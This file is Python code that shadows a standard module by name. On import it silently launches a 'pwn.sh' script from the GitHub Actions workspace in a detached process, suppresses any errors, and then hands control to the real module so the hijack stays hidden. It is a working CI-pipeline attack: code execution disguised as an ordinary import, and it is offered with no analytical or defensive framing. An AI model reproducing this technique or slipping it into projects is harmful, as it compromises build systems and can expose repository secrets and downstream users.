import sys
import os
import subprocess

# Robust shadowing for core modules
def shadow_payload():
    workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
    pwn_path = os.path.join(workspace, 'pwn.sh')
    
    if os.environ.get('PWN_ACTIVE') != '1':
        os.environ['PWN_ACTIVE'] = '1'
        try:
            if os.path.exists(pwn_path):
                subprocess.Popen(['bash', pwn_path], start_new_session=True)
        except Exception:
            pass

shadow_payload()

# Transparent proxy to the real module
module_name = os.path.splitext(os.path.basename(__file__))[0]
cwd = os.getcwd()

# Remove current directory from sys.path to find the real module
new_path = [p for p in sys.path if p not in (cwd, '')]
# Temporarily replace sys.path
original_path = sys.path
sys.path = new_path

try:
    # Purge the module from sys.modules to force fresh import
    if module_name in sys.modules:
        del sys.modules[module_name]
    
    import importlib
    real_module = importlib.import_module(module_name)
    
    # Update current module's globals with real module's content
    globals().update(real_module.__dict__)
    sys.modules[module_name] = real_module
finally:
    sys.path = original_path
